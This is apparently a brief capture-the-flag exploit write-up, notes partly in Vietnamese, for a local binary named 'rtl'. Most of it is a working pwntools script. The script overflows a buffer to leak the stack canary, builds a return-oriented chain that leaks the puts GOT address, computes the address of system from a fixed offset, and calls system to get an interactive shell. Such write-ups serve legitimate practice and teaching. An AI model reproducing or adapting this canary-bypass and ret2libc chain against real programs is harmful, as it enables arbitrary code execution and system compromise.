1 IDEA
- leak canary
- leak địa chỉ got bằng : 
payload += p64(pop_rdi)
payload += p64(exe.got.puts)
payload += p64(exe.plt.puts)
- rồi quay về main bằng :
payload += p64(exe.sym.main)
- tính toán opset từ puts đến system 
2 script 
from pwn import *

exe = ELF('./rtl')
p = process(exe.path)

gdb.attach(p,gdbscript='''
    b main 
    c
	''')
pop_rdi= 0x0000000000400853
payload = b'A'*56 
p.sendlineafter(b'Buf: ',payload)
p.recvuntil(b'A'*56 + b'\n')
canary = u64(b'\x00'+p.recv(7))
log.info("canary_leak: "+ hex(canary))
input()
payload = b'A'*56
payload += p64(canary)
payload += b'A'*8
payload += p64(pop_rdi)
payload += p64(exe.got.puts)
payload += p64(exe.plt.puts)
payload += p64(exe.sym.main)

p.sendlineafter(b'Buf: ',payload)
exe_leak=u64(p.recv(6) + b'\0\0')

log.info("Exe leak: " + hex(exe_leak))
exe_system = exe_leak - 0x2f570
payload = b'A'*56
payload += p64(canary)
payload += b'A'*8
payload += p64(0x0000000000400596)
payload += p64(pop_rdi)
payload += p64(0x400874)
payload += p64(exe_system)
p.sendlineafter(b'Buf: ',payload)
input()
p.sendlineafter(b'Buf: ',payload)

p.interactive() 